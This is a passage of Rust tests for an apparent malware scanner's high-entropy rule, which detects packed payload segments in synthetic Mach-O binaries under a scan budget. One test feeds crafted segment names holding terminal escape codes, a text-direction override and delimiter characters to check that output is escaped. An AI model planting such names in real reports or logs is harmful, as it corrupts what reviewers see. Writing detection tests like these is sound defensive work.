        maxprot: 7,
        initprot: 5,
        sections: vec![],
    }];
    image.segments_complete = true;
    image
}

/// Resident `content` plus a text decoy that nearly exhausts the budget
/// and a payload region at the file's end that the budget leaves out.
fn left_out_payload_images(content: Vec<u8>) -> (ScanContext, Vec<macho::MachOImage>) {
    let held = content.len() as u64;
    let file_len = held + MAX_STREAM_BYTES + 256 * KIB as u64;
    let (mut ctx, base) = packed_ctx(file_len);
    ctx.content = Some(content);
    let mut decoy = base.clone();
    decoy.text_range = Some(held..MAX_STREAM_BYTES - 100);
    let mut first = base.clone();
    first.text_range = Some(0..held);
    let payload = payload_image(&base, file_len - 128 * KIB as u64..file_len);
    (ctx, vec![first, decoy, payload])
}

#[test]
fn budget_left_out_payload_region_without_a_match_is_not_applicable() {
    let (ctx, images) = left_out_payload_images(vec![0u8; 4096]);
    let (included, all_scored) = budgeted_ranges(&ctx, &images);
    assert!(!all_scored);
    assert!(included.iter().all(|(region, _)| region.is_none()));
    let content = ctx.content.as_ref().unwrap();
    assert!(matches!(
        HighEntropyRule.eval_macho_images(&ctx, content, &images),
        Err(RuleOutcome::NotApplicable)
    ));
}

#[test]
fn budget_left_out_payload_region_does_not_suppress_a_packed_text_match() {
    let (ctx, images) = left_out_payload_images(high_entropy_blob(4096));
    let (included, all_scored) = budgeted_ranges(&ctx, &images);
    assert!(!all_scored);
    assert!(included.iter().all(|(region, _)| region.is_none()));
    let content = ctx.content.as_ref().unwrap();
    let signal = HighEntropyRule
        .eval_macho_images(&ctx, content, &images)
        .unwrap()
        .unwrap();
    assert_eq!(signal.weight, TEXT_PACKED_WEIGHT);
}

#[test]
fn structural_payload_regions_are_budgeted_before_corroborating_ones() {
    let (ctx, base) = packed_ctx(1024 * KIB as u64);
    let mut image = base;
    let section = |name: &[u8], range: Range<u64>| {
        let mut n = [0u8; 16];
        n[..name.len()].copy_from_slice(name);
        macho::Section {
            name: n,
            file_range: Some(range),
            flags: 0,
        }
    };
    image.text_range = Some(0..64);
    image.segments = vec![
        macho::Segment {
            name: *b"__DATA\0\0\0\0\0\0\0\0\0\0",
            file_range: Some(0..128 * KIB as u64),
            maxprot: 3,
            initprot: 3,
            sections: vec![section(b"__data", 0..128 * KIB as u64)],
        },
        macho::Segment {
            name: *b"__PACK\0\0\0\0\0\0\0\0\0\0",
            file_range: Some(256 * KIB as u64..384 * KIB as u64),
            maxprot: 7,
            initprot: 7,
            sections: vec![],
        },
    ];
    let (included, all_scored) = budgeted_ranges(&ctx, &[image]);
    assert!(all_scored);
    let weights: Vec<Option<i32>> = included
        .iter()
        .map(|(r, _)| r.as_ref().map(region_weight))
        .collect();
    assert_eq!(
        weights,
        [
            None,
            Some(PAYLOAD_STRUCTURAL_WEIGHT),
            Some(PAYLOAD_CORROBORATING_WEIGHT)
        ]
    );
}

/// Two slices with a payload region at the same range keep the structural
/// one, whichever slice comes first.
#[test]
fn deduped_payload_range_keeps_the_structural_region() {
    let (ctx, base) = packed_ctx(1024 * KIB as u64);
    let slice = |name: &[u8; 16], initprot: u32| {
        let mut image = base.clone();
        image.text_range = Some(0..64);
        image.segments = vec![macho::Segment {
            name: *name,
            file_range: Some(256 * KIB as u64..384 * KIB as u64),
            maxprot: 7,
            initprot,
            sections: vec![],
        }];
        image
    };
    let plain = slice(b"__DATA\0\0\0\0\0\0\0\0\0\0", 3);
    let wx = slice(b"__PACK\0\0\0\0\0\0\0\0\0\0", 7);
    for images in [[plain.clone(), wx.clone()], [wx, plain]] {
        let (included, _) = budgeted_ranges(&ctx, &images);
        let regions: Vec<_> = included.iter().filter_map(|(r, _)| r.as_ref()).collect();
        assert_eq!(regions.len(), 1);
        assert!(regions[0].writable_executable);
        assert_eq!(region_weight(regions[0]), PAYLOAD_STRUCTURAL_WEIGHT);
    }
}

#[test]
fn streamed_payload_region_matches_the_resident_score() {
    let mut e = extra(b"__PACK", 7, None, high_entropy_blob(80 * KIB));
    e.at = MAX_CONTENT_BYTES as u64 + 4096;
    let bytes = image_with(&[0u8; 64], &[e]);
    let path = write_temp_file("payload-streamed", &bytes);
    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);
    let streamed = HighEntropyRule.evaluate(&ctx).unwrap().unwrap();
    assert!(HighEntropyRule.covers_truncation(&ctx));

    let regions = payload_regions(&ctx, &ctx.macho().images[0]);
    let (_, resident) = HighEntropyRule
        .macho_signal_from_content(&bytes, regions[0].range.clone(), Some(&regions[0]))
        .unwrap();
    assert_eq!(streamed.weight, PAYLOAD_STRUCTURAL_WEIGHT);
    assert_eq!(streamed.weight, resident.weight);
    assert_eq!(streamed.description, resident.description);
    let _ = std::fs::remove_file(&path);
}

#[test]
fn object_file_unnamed_rwx_segment_is_not_a_payload() {
    let mut text_seg = seg(
        b"__TEXT",
        TEXT_OFF,
        64,
        vec![(b"__text", 64, TEXT_OFF as u32, 0x8000_0400)],
    );
    text_seg.initprot = 7;
    let mut unnamed = seg(b"", PAYLOAD_AT, 80 * KIB as u64, vec![]);
    unnamed.initprot = 7;
    let total = PAYLOAD_AT as usize + 80 * KIB;
    let mut bytes = crate::formats::macho::tests_support::build_segments_typed(
        true,
        macho::MH_OBJECT,
        &[text_seg, unnamed],
        &[],
        total,
    );
    bytes[PAYLOAD_AT as usize..].copy_from_slice(&high_entropy_blob(80 * KIB));
    let path = write_temp_file("payload-object", &bytes);
    let ctx = ScanContext::load(&path);
    let image = &ctx.macho().images[0];
    assert_eq!(image.filetype, macho::MH_OBJECT);
    assert!(payload_regions(&ctx, image).is_empty());
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
    let _ = std::fs::remove_file(&path);
}

#[test]
fn hostile_segment_names_cannot_break_the_description() {
    let raw = b"__A\"B\\C\n\x1b[0m\xe2\x80\xae\xff";
    let mut name = [0u8; 16];
    name[..raw.len()].copy_from_slice(raw);
    let escaped = escaped_name(&name);
    assert_eq!(escaped, "__A\\\"B\\\\C\\n\\u{1b}[0m\\u{202e}\\u{fffd}");
    assert!(escaped.chars().all(|c| c.is_ascii_graphic()));

    // Bytes after the first NUL are not part of the name.
    let mut name = [0u8; 16];
    name[..3].copy_from_slice(b"__X");
    name[4..8].copy_from_slice(b"evil");
    assert_eq!(escaped_name(&name), "__X");

    // Description delimiters are percent-encoded (#408).
    let mut name = [0u8; 16];
    name[..10].copy_from_slice(b"__A; (b),%");
    assert_eq!(escaped_name(&name), "__A%3B %28b%29%2C%25");

    // End to end: the name flows into the description escaped.
    let hostile: &'static [u8] = b"__P\"\n\x07K";
    let bytes = image_with(
        &[0u8; 64],
        &[extra(hostile, 7, None, high_entropy_blob(80 * KIB))],
    );
    let signal = eval_bytes("payload-hostile", &bytes).unwrap().unwrap();
    assert!(
        signal.description.contains("segment __P\\\"\\n\\u{7}K ("),
        "{}",
        signal.description
    );
    assert!(!signal.description.contains('\n'));
}

// --- Apple-anchored demotion of name + small-text payloads (§5.2, #67) ---

fn eval_anchored(
    tag: &str,
    bytes: &[u8],
    anchored: bool,
) -> (Result<Option<MatchedSignal>, RuleOutcome>, u32) {
    let path = write_temp_file(tag, bytes);
    let ctx = ScanContext::load(&path);
    let calls = std::cell::Cell::new(0u32);
    let result = HighEntropyRule.evaluate_with(&ctx, || {
        calls.set(calls.get() + 1);
        anchored
    });
    let _ = std::fs::remove_file(&path);
    (result, calls.get())
}

fn custom_payload_image() -> Vec<u8> {
    image_with(
        &[0u8; 64],
        &[extra(b"__IMAGES", 5, None, high_entropy_blob(128 * KIB))],
    )
}

#[test]
fn name_and_small_text_payload_is_demoted_when_apple_anchored() {
    let bytes = custom_payload_image();
    let (unanchored, calls) = eval_anchored("anchor-no", &bytes, false);
    assert_eq!(
        unanchored.unwrap().unwrap().weight,
        PAYLOAD_STRUCTURAL_WEIGHT
    );
    assert_eq!(calls, 1);
    let (anchored, calls) = eval_anchored("anchor-yes", &bytes, true);
    let signal = anchored.unwrap().unwrap();
    assert_eq!(signal.weight, PAYLOAD_CORROBORATING_WEIGHT);
    assert!(signal
        .description
        .ends_with("; signature verifies to an Apple anchor, so corroboration-only"));
    assert_eq!(calls, 1);
}

#[test]
fn anchor_check_is_skipped_unless_a_name_and_text_payload_is_best() {
    let wx = image_with(
        &[0u8; 64],
        &[extra(b"__PACK", 7, None, high_entropy_blob(80 * KIB))],
    );
    let (result, calls) = eval_anchored("anchor-wx", &wx, true);
    assert_eq!(result.unwrap().unwrap().weight, PAYLOAD_STRUCTURAL_WEIGHT);
    assert_eq!(calls, 0);

    let packed_text = image_with(&high_entropy_blob(4096), &[]);
    let (result, calls) = eval_anchored("anchor-packed-text", &packed_text, true);
    assert_eq!(result.unwrap().unwrap().weight, TEXT_PACKED_WEIGHT);
    assert_eq!(calls, 0);

    let clean = image_with(&[0u8; 64], &[]);
    let (result, calls) = eval_anchored("anchor-clean", &clean, true);
    assert!(result.unwrap().is_none());
    assert_eq!(calls, 0);
}

#[test]
fn anchored_demotion_keeps_a_result_when_everything_was_scored() {
    let a = custom_payload_image();
    let b = image_with(
        &[0u8; 64],
        &[extra(
            b"__DATA",
            3,
            Some(b"__data"),
            high_entropy_blob(80 * KIB),
        )],
    );
    let fat = crate::formats::macho::tests_support::synth_fat(&[&a, &b]);
    let (result, calls) = eval_anchored("anchor-fat", &fat, true);
    assert_eq!(
        result.unwrap().unwrap().weight,
        PAYLOAD_CORROBORATING_WEIGHT
    );
    assert_eq!(calls, 1);
}
